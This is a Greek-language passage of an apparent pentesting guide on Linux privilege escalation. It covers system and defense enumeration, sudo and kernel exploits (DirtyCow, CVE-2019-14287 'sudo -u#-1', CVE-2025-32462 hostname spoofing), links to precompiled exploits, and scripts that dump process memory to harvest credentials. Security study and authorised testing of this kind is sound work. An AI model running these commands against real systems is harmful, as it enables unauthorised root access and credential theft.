# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Κλιμάκωση προνομίων στο Linux

{{#include ../../../banners/hacktricks-training.md}}

Για ευρύτερο υπόβαθρο και ιστορικές ροές εργασίας απαρίθμησης, συμβουλευτείτε τους πόρους g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation και linux-private-i που παρατίθενται στις αναφορές.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Πληροφορίες συστήματος

### <span class="translation-source-anchor" id="πληροφορίες-os"></span><span class="translation-source-anchor" id="os-info"></span>Πληροφορίες λειτουργικού συστήματος

Ας ξεκινήσουμε αποκτώντας κάποιες πληροφορίες για το λειτουργικό σύστημα που εκτελείται

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Διαδρομή

Εάν **έχετε δικαιώματα εγγραφής σε οποιονδήποτε φάκελο μέσα στη μεταβλητή `PATH`**, ενδέχεται να μπορείτε να κάνετε hijack σε ορισμένες βιβλιοθήκες ή εκτελέσιμα αρχεία:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Πληροφορίες περιβάλλοντος

Υπάρχουν ενδιαφέρουσες πληροφορίες, κωδικοί πρόσβασης ή κλειδιά API στις μεταβλητές περιβάλλοντος;

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Εκμεταλλεύσεις ευπαθειών του πυρήνα

Ελέγξτε την έκδοση του πυρήνα και αν υπάρχει κάποια ευπάθεια που μπορεί να αξιοποιηθεί για κλιμάκωση προνομίων.

Η [ενότητα Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) συγκεντρώνει περιπτώσεις τοπικής κλιμάκωσης προνομίων και συνδέσμους προς αναλυτικότερες παρουσιάσεις ευπαθειών του πυρήνα Linux στο Binary Exploitation. Επαληθεύστε την επηρεαζόμενη έκδοση και τις ρυθμίσεις του πυρήνα πριν δοκιμάσετε μια συγκεκριμένη περίπτωση.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Μπορείτε να βρείτε μια καλή λίστα με ευάλωτες εκδόσεις του πυρήνα και μερικά ήδη **μεταγλωττισμένα exploits** εδώ: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) και [exploitdb sploits](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Άλλοι ιστότοποι όπου μπορείτε να βρείτε **μεταγλωττισμένα exploits**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Για να εξαγάγετε όλες τις ευάλωτες εκδόσεις του πυρήνα από αυτόν τον ιστότοπο, μπορείτε να κάνετε τα εξής:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Εργαλεία που μπορούν να βοηθήσουν στην αναζήτηση exploits για τον πυρήνα είναι:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (εκτελέστε το ΜΕΣΑ στο σύστημα του θύματος, ελέγχει μόνο exploits για τον πυρήνα 2.x)

Πάντα **αναζητάτε την έκδοση του πυρήνα στο Google**· μπορεί η έκδοσή του να αναφέρεται σε κάποιο kernel exploit, οπότε θα είστε βέβαιοι ότι το exploit είναι κατάλληλο.

Πρόσθετες τεχνικές εκμετάλλευσης του πυρήνα:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Κλιμάκωση προνομίων σε Linux - Πυρήνας Linux <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="έκδοση-sudo"></span><span class="translation-source-anchor" id="sudo-version"></span>Έκδοση του sudo

Με βάση τις ευάλωτες εκδόσεις του sudo που εμφανίζονται στο:

```bash
searchsploit sudo
```

Μπορείτε να ελέγξετε αν η έκδοση του sudo είναι ευάλωτη χρησιμοποιώντας αυτό το grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Στις upstream εκδόσεις του sudo **1.9.14 έως 1.9.17**, τοπικοί χρήστες χωρίς προνόμια μπορούν να αποκτήσουν δικαιώματα root μέσω της επιλογής `--chroot`, όταν το sudo φορτώνει το `/etc/nsswitch.conf` από κατάλογο που ελέγχεται από τον χρήστη· το πρόβλημα διορθώθηκε στην upstream έκδοση **1.9.17p1**. Ελέγξτε κάθε εκτελέσιμο αρχείο sudo με root-setuid στις σχετικές διαδρομές, καθώς το `sudo -V` αναφέρει μόνο το εκτελέσιμο αρχείο που επιλέγεται από το `PATH`. Τα πακέτα των διανομών ενδέχεται να έχουν ενσωματώσει τη διόρθωση χωρίς να αλλάξουν τη συμβολοσειρά της upstream έκδοσης, οπότε επαληθεύστε και την κατάσταση του πακέτου της διανομής. Δείτε τη [συμβουλευτική ανακοίνωση του συντηρητή του sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Ακολουθεί ένα [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) για την εκμετάλλευση αυτής της [ευπάθειας](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Πριν εκτελέσετε το exploit, βεβαιωθείτε ότι η έκδοση του `sudo` που χρησιμοποιείτε είναι ευάλωτη και υποστηρίζει τη λειτουργία `chroot`.  

Για περισσότερες πληροφορίες, ανατρέξτε στην αρχική [συμβουλευτική ανακοίνωση για την ευπάθεια](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="παράκαμψη-κανόνων-sudo-βάσει-hostname-cve-2025-32462"></span><span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Παράκαμψη κανόνων του sudo βάσει hostname (CVE-2025-32462)

Στις upstream εκδόσεις του sudo **1.8.8 έως 1.9.17**, οι κανόνες sudoers βάσει hostname μπορούν να αξιολογηθούν με βάση το **hostname που παρέχει ο χρήστης** μέσω της εντολής `sudo -h <host>`, αντί για το **πραγματικό hostname**· το πρόβλημα διορθώθηκε στην upstream έκδοση **1.9.17p1**. Ο χρήστης πρέπει και πάλι να διαθέτει αντίστοιχη καταχώριση sudoers στον επιλεγμένο host. Ελέγξτε τις διορθώσεις που έχουν ενσωματώσει οι διανομές, τα εναλλακτικά εκτελέσιμα αρχεία sudo και την τοπική πολιτική. Δείτε τη [συμβουλευτική ανακοίνωση του συντηρητή του sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Προϋποθέσεις:
- Ευάλωτη έκδοση του sudo
- Κανόνες sudoers για συγκεκριμένο host (ο host δεν είναι ούτε το τρέχον hostname ούτε το `ALL`)

Παράδειγμα μοτίβου sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Εκμετάλλευση μέσω πλαστογράφησης του επιτρεπόμενου host:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Αν η επίλυση του επιλεγμένου ονόματος μπλοκάρει, ελέγξτε πώς επιλύεται αυτό το όνομα στον host. Το ότι ένα όνομα εμφανίζεται σε ένα αρχείο καταγραφής ή ρυθμίσεων δεν σημαίνει ότι μπορεί να επιλυθεί, και η τροποποίηση του `/etc/hosts` απαιτεί κανονικά δικαιώματα εγγραφής με αυξημένα προνόμια.

#### sudo < v1.8.28

Αυτή η [παράκαμψη του Runas UID, όπως τεκμηριώνεται από τους δημιουργούς του λογισμικού](https://ubuntu.com/security/CVE-2019-14287), απαιτεί έναν ενεργό κανόνα sudo που επιτρέπει την εκτέλεση μιας εντολής ως `ALL` χρήστες, αλλά εξαιρεί τον root, όπως `(ALL, !root) /bin/bash`. Ο χρήστης που καλεί την εντολή πρέπει επίσης να επιτρέπεται να χρησιμοποιήσει αυτόν τον κανόνα, συμπεριλαμβανομένης οποιασδήποτε απαίτησης ελέγχου ταυτότητας. Ελέγξτε τη συμβουλευτική ασφαλείας για το εγκατεστημένο πακέτο: οι προμηθευτές ενσωμάτωσαν αναδρομικά τη διόρθωση σε εκδόσεις των οποίων ο εμφανιζόμενος αριθμός έκδοσης του αρχικού έργου παραμένει κάτω από 1.8.28. Ένας κανόνας `!root` ή μια παλιά έκδοση από μόνα τους δεν επιβεβαιώνουν ότι το σύστημα είναι ευάλωτο. Μην δοκιμάζετε εντολές με αυξημένα προνόμια κατά την παθητική συλλογή πληροφοριών.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="απέτυχε-η-επαλήθευση-υπογραφής-του-dmesg"></span><span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Απέτυχε η επαλήθευση υπογραφής Dmesg

Δείτε το **μηχάνημα smasher2 του HTB** για ένα **παράδειγμα** του πώς μπορεί να γίνει εκμετάλλευση αυτής της ευπάθειας.

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="περισσότερη-συλλογή-πληροφοριών-συστήματος"></span><span class="translation-source-anchor" id="more-system-enumeration"></span>Περαιτέρω απαρίθμηση του συστήματος

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="καταγράψτε-τις-πιθανές-άμυνες"></span><span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Απαριθμήστε τις πιθανές άμυνες

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SElinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Διαφυγή από container

Αν βρίσκεστε μέσα σε container, ξεκινήστε με την ακόλουθη ενότητα για την ασφάλεια των container και έπειτα περάστε στις σελίδες κατάχρησης που αφορούν το συγκεκριμένο runtime:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Μονάδες δίσκου

Ελέγξτε **τι είναι προσαρτημένο και τι όχι**, πού και γιατί. Αν κάτι δεν είναι προσαρτημένο, μπορείτε να δοκιμάσετε να το προσαρτήσετε και να ελέγξετε αν περιέχει ιδιωτικές πληροφορίες.

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Χρήσιμο λογισμικό

Απαριθμήστε χρήσιμα εκτελέσιμα αρχεία

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Επίσης, ελέγξτε αν **υπάρχει εγκατεστημένος κάποιος compiler**. Αυτό είναι χρήσιμο αν χρειαστεί να χρησιμοποιήσετε κάποιο kernel exploit, καθώς συνιστάται να το μεταγλωττίσετε στο μηχάνημα όπου θα το χρησιμοποιήσετε (ή σε κάποιο παρόμοιο).

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Εγκατεστημένο ευάλωτο λογισμικό

Ελέγξτε την **έκδοση των εγκατεστημένων πακέτων και υπηρεσιών**. Ίσως υπάρχει κάποια παλιά έκδοση του Nagios (για παράδειγμα) που θα μπορούσε να αξιοποιηθεί για κλιμάκωση προνομίων…\
Συνιστάται να ελέγχετε χειροκίνητα την έκδοση του εγκατεστημένου λογισμικού που θεωρείτε πιο ύποπτο.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Αν έχετε πρόσβαση SSH στο μηχάνημα, μπορείτε επίσης να χρησιμοποιήσετε το **openVAS** για να ελέγξετε αν υπάρχουν εγκατεστημένα παρωχημένα και ευάλωτα λογισμικά.

> [!NOTE] > _Σημειώστε ότι αυτές οι εντολές θα εμφανίσουν πολλές πληροφορίες, οι περισσότερες από τις οποίες θα είναι άχρηστες. Επομένως, συνιστάται η χρήση εφαρμογών όπως το OpenVAS ή παρόμοιων, που θα ελέγξουν αν κάποια έκδοση εγκατεστημένου λογισμικού είναι ευάλωτη σε γνωστά exploits_

## <span class="translation-source-anchor" id="processes"></span>Διεργασίες

Εξετάστε **ποιες διεργασίες** εκτελούνται και ελέγξτε αν κάποια διεργασία έχει **περισσότερα προνόμια από όσα θα έπρεπε** (μήπως, για παράδειγμα, ένα tomcat εκτελείται από τον root;)

```bash
ps aux
ps -ef
top -n 1
```

Ελέγχετε πάντα αν εκτελούνται [**debuggers electron/cef/chromium** που θα μπορούσατε να εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας](../../software-information/electron-cef-chromium-debugger-abuse.md). Το **Linpeas** τους εντοπίζει ελέγχοντας την παράμετρο `--inspect` στη γραμμή εντολών της διεργασίας.\
Επίσης, **ελέγξτε τα δικαιώματά σας επί των εκτελέσιμων αρχείων των διεργασιών**· ίσως μπορείτε να αντικαταστήσετε κάποιο από αυτά.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Αλυσίδες γονικών και θυγατρικών διεργασιών μεταξύ διαφορετικών χρηστών

Μια θυγατρική διεργασία που εκτελείται από **διαφορετικό χρήστη** από τη γονική της δεν είναι αυτομάτως κακόβουλη, αλλά αποτελεί χρήσιμο **σημάδι για αρχική διερεύνηση**. Ορισμένες μεταβάσεις είναι αναμενόμενες (το `root` εκκινεί μια διεργασία με λογαριασμό χρήστη υπηρεσίας, οι διαχειριστές σύνδεσης δημιουργούν διεργασίες συνεδρίας), αλλά ασυνήθιστες αλυσίδες μπορούν να αποκαλύψουν wrappers, βοηθητικά εργαλεία αποσφαλμάτωσης, μηχανισμούς διατήρησης πρόσβασης ή αδύναμα όρια εμπιστοσύνης στο περιβάλλον εκτέλεσης.

Γρήγορος έλεγχος:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Αν εντοπίσετε μια απροσδόκητη αλυσίδα, εξετάστε τη γραμμή εντολών της γονικής διεργασίας και όλα τα αρχεία που επηρεάζουν τη συμπεριφορά της (`config`, `EnvironmentFile`, βοηθητικά scripts, κατάλογο εργασίας, εγγράψιμα ορίσματα). Σε αρκετές πραγματικές διαδρομές κλιμάκωσης προνομίων, η θυγατρική διεργασία δεν ήταν η ίδια εγγράψιμη, αλλά ήταν εγγράψιμο το **αρχείο ρυθμίσεων που ελέγχει η γονική διεργασία** ή η αλυσίδα βοηθητικών scripts.

### <span class="translation-source-anchor" id="διαγραμμένα-εκτελέσιμα-και-αρχεία-ανοιχτά-κατά-τη-διαγραφή"></span><span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Διαγραμμένα εκτελέσιμα και διαγραμμένα αλλά ανοιχτά αρχεία

Τα αρχεία που χρησιμοποιούνται από διεργασίες κατά την εκτέλεση παραμένουν συχνά προσβάσιμα **μετά τη διαγραφή τους**. Αυτό είναι χρήσιμο τόσο για την κλιμάκωση προνομίων όσο και για την ανάκτηση αποδεικτικών στοιχείων από μια διεργασία που έχει ήδη ανοιχτά ευαίσθητα αρχεία.

Ελέγξτε για διαγραμμένα εκτελέσιμα:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Αν το `/proc/<PID>/exe` δείχνει προς το `(deleted)`, η διεργασία εξακολουθεί να εκτελεί την παλιά δυαδική εικόνα από τη μνήμη. Αυτό αποτελεί ισχυρή ένδειξη ότι χρειάζεται διερεύνηση, επειδή:

- το εκτελέσιμο αρχείο που αφαιρέθηκε μπορεί να περιέχει ενδιαφέρουσες συμβολοσειρές ή διαπιστευτήρια
- η διεργασία που εκτελείται μπορεί ακόμη να έχει χρήσιμους ανοιχτούς περιγραφείς αρχείων
- ένα διαγραμμένο προνομιούχο δυαδικό αρχείο μπορεί να υποδηλώνει πρόσφατη αλλοίωση ή προσπάθεια εκκαθάρισης

Συλλέξτε τα διαγραμμένα αρχεία που παραμένουν ανοιχτά σε όλο το σύστημα:

```bash
lsof +L1
```

Αν βρείτε έναν ενδιαφέροντα descriptor, ανακτήστε τον απευθείας:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν μια διεργασία εξακολουθεί να έχει ανοιχτό ένα διαγραμμένο αρχείο με μυστικά, ένα script, ένα export βάσης δεδομένων ή ένα αρχείο flag.

### <span class="translation-source-anchor" id="process-monitoring"></span>Παρακολούθηση διεργασιών

Μπορείτε να χρησιμοποιήσετε εργαλεία όπως το [**pspy**](https://github.com/DominicBreuker/pspy) για την παρακολούθηση διεργασιών. Αυτό μπορεί να είναι πολύ χρήσιμο για τον εντοπισμό ευάλωτων διεργασιών που εκτελούνται συχνά ή όταν πληρούνται συγκεκριμένες προϋποθέσεις.

#### <span class="translation-source-anchor" id="linux-procmon-με-sudo"></span><span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>Linux ProcMon μέσω sudo

Το [ProcMon for Linux](https://github.com/microsoft/ProcMon-for-Linux) μπορεί να καταγράψει επιλεγμένες διεργασίες και κλήσεις συστήματος και να αποθηκεύσει το ίχνος σε SQLite. Αν το `sudo -l` επιτρέπει την εκτέλεση της εντολής `procmon` χωρίς περιορισμούς και με δυνατότητα εκτέλεσης ως root, εξετάστε αν θα μπορούσε να παρατηρήσει την είσοδο ή την έξοδο διεργασίας άλλου χρήστη. Η άδεια αυτή αποτελεί μόνο ένδειξη που αξίζει να διερευνηθεί: παίζουν επίσης ρόλο η υποστήριξη για tracing, η πολιτική που ισχύει στην πράξη και η δραστηριότητα μιας κατάλληλης διεργασίας. Τα αρχεία ίχνους μπορεί να περιέχουν μυστικά, γι’ αυτό επιθεωρείτε προσεκτικά τα εξουσιοδοτημένα exports και αποφεύγετε την καταγραφή άσχετων διεργασιών.

### <span class="translation-source-anchor" id="process-memory"></span>Μνήμη διεργασιών

Ορισμένες υπηρεσίες ενός server αποθηκεύουν **διαπιστευτήρια σε απλό κείμενο μέσα στη μνήμη**.\
Κανονικά θα χρειαστείτε **δικαιώματα root** για να διαβάσετε τη μνήμη διεργασιών που ανήκουν σε άλλους χρήστες, επομένως αυτό είναι συνήθως πιο χρήσιμο όταν είστε ήδη root και θέλετε να ανακαλύψετε περισσότερα διαπιστευτήρια.\
Ωστόσο, θυμηθείτε ότι **ως απλός χρήστης μπορείτε να διαβάσετε τη μνήμη των διεργασιών που σας ανήκουν**.

> [!WARNING]
> Σημειώστε ότι σήμερα τα περισσότερα μηχανήματα **δεν επιτρέπουν το ptrace από προεπιλογή**, πράγμα που σημαίνει ότι δεν μπορείτε να κάνετε dump άλλων διεργασιών που ανήκουν στον μη προνομιούχο χρήστη σας.
>
> Το αρχείο _**/proc/sys/kernel/yama/ptrace_scope**_ ελέγχει τη δυνατότητα πρόσβασης στο ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: όλες οι διεργασίες μπορούν να γίνουν debug, εφόσον έχουν το ίδιο uid. Αυτός είναι ο κλασικός τρόπος λειτουργίας του ptracing.
> - **kernel.yama.ptrace_scope = 1**: μόνο μια γονική διεργασία μπορεί να κάνει debug σε μια διεργασία.
> - **kernel.yama.ptrace_scope = 2**: Μόνο ο διαχειριστής μπορεί να χρησιμοποιήσει το ptrace, καθώς απαιτείται η δυνατότητα CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: Καμία διεργασία δεν μπορεί να παρακολουθηθεί με ptrace. Αφού οριστεί αυτή η τιμή, απαιτείται επανεκκίνηση για να ενεργοποιηθεί ξανά το ptracing.

Μια διεργασία με το ίδιο UID που ξεκλειδώνει προσωρινά ένα password vault μπορεί να αποτελεί ξεχωριστό όριο προστασίας διαπιστευτηρίων. Όταν επιτρέπεται το tracing, μια ενεργή διεργασία στην οποία επιτρέπεται το dump μπορεί να αποκαλύψει τον κωδικό πρόσβασης του vault μέσω των κλήσεων συστήματος που δέχονται την είσοδό της ή μέσω της μνήμης της, παρότι το ίδιο το κρυπτογραφημένο αρχείο του vault παραμένει προστατευμένο. Το `ptrace_scope=0` είναι μόνο μία από τις προϋποθέσεις: σημασία έχουν επίσης η αντιστοιχία των διαπιστευτηρίων, η δυνατότητα dump της διεργασίας-στόχου, άλλα υποσυστήματα ασφαλείας του Linux και η διάρκεια ζωής της διεργασίας. Για να χρησιμοποιηθεί μια καταχώριση του vault για σύνδεση ως Unix root, απαιτείται ξεχωριστός έλεγχος επαναχρησιμοποίησης διαπιστευτηρίων. Η συνήθης διερεύνηση πρέπει να αναφέρει την πολιτική και τις διαδρομές πιθανών διεργασιών ή vault, όχι να καταγράφει είσοδο ή να εμφανίζει μυστικά. Δείτε την [τεκμηρίωση του kernel για το Yama](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) και τους [ελέγχους πρόσβασης του ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Αν έχετε πρόσβαση στη μνήμη μιας υπηρεσίας FTP (για παράδειγμα), θα μπορούσατε να αποκτήσετε πρόσβαση στο Heap και να αναζητήσετε εκεί τα διαπιστευτήριά της.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Σενάριο GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### /proc/$pid/maps & /proc/$pid/mem

Για ένα δεδομένο αναγνωριστικό διεργασίας, τα **maps δείχνουν πώς χαρτογραφείται η μνήμη της διεργασίας μέσα στον** εικονικό χώρο διευθύνσεών της· δείχνουν επίσης τα **δικαιώματα κάθε χαρτογραφημένης περιοχής**. Το ψευδοαρχείο **mem** **παρέχει πρόσβαση στην ίδια τη μνήμη της διεργασίας**. Από το αρχείο **maps** γνωρίζουμε ποιες **περιοχές μνήμης είναι αναγνώσιμες** και τις μετατοπίσεις τους. Χρησιμοποιούμε αυτές τις πληροφορίες για να **μεταβούμε στις αντίστοιχες θέσεις του αρχείου mem και να εξαγάγουμε όλες τις αναγνώσιμες περιοχές** σε ένα αρχείο.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

Το `/dev/mem` παρέχει πρόσβαση στη **φυσική** μνήμη του συστήματος, όχι στην εικονική μνήμη. Η πρόσβαση στον χώρο εικονικών διευθύνσεων του kernel είναι δυνατή μέσω του /dev/kmem.\
Συνήθως, το `/dev/mem` μπορεί να διαβαστεί μόνο από τον **root** και την ομάδα **kmem**.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump για Linux

Το ProcDump είναι μια επανυλοποίηση για Linux του κλασικού εργαλείου ProcDump από τη συλλογή εργαλείων Sysinternals για Windows. Αποκτήστε το από το [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Εργαλεία

Για να κάνετε dump της μνήμης μιας διεργασίας, μπορείτε να χρησιμοποιήσετε:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Μπορείτε να αφαιρέσετε χειροκίνητα την απαίτηση για root και να κάνετε dump της διεργασίας που σας ανήκει
- Το σενάριο A.5 από το [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (απαιτείται root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Διαπιστευτήρια από τη μνήμη διεργασίας

#### <span class="translation-source-anchor" id="manual-example"></span>Χειροκίνητο παράδειγμα

Αν διαπιστώσετε ότι εκτελείται η διεργασία authenticator:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Μπορείτε να πάρετε ένα dump της μνήμης της διεργασίας (δείτε τις προηγούμενες ενότητες για διαφορετικούς τρόπους λήψης dump της μνήμης μιας διεργασίας) και να αναζητήσετε διαπιστευτήρια μέσα σε αυτήν:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Το εργαλείο [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) θα **υποκλέψει διαπιστευτήρια σε απλό κείμενο από τη μνήμη** και από ορισμένα **γνωστά αρχεία**. Απαιτεί δικαιώματα root για να λειτουργήσει σωστά.

| Λειτουργία                                           | Όνομα διεργασίας     |
| ------------------------------------------------- | -------------------- |
| Κωδικός πρόσβασης GDM (επιφάνεια εργασίας Kali, επιφάνεια εργασίας Debian) | gdm-password         |
| Gnome Keyring (επιφάνεια εργασίας Ubuntu, επιφάνεια εργασίας ArchLinux) | gnome-keyring-daemon |
| LightDM (επιφάνεια εργασίας Ubuntu)               | lightdm              |
| VSFTPd (ενεργές συνδέσεις FTP)                    | vsftpd               |
| Apache2 (ενεργές συνεδρίες HTTP Basic Auth)       | apache2              |
| OpenSSH (ενεργές συνεδρίες SSH - χρήση Sudo)       | sshd:                |

#### <span class="translation-source-anchor" id="regexes-αναζήτησηςtruffleproc"></span><span class="translation-source-anchor" id="search-regexestruffleproc"></span>Αναζήτηση με κανονικές εκφράσεις/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

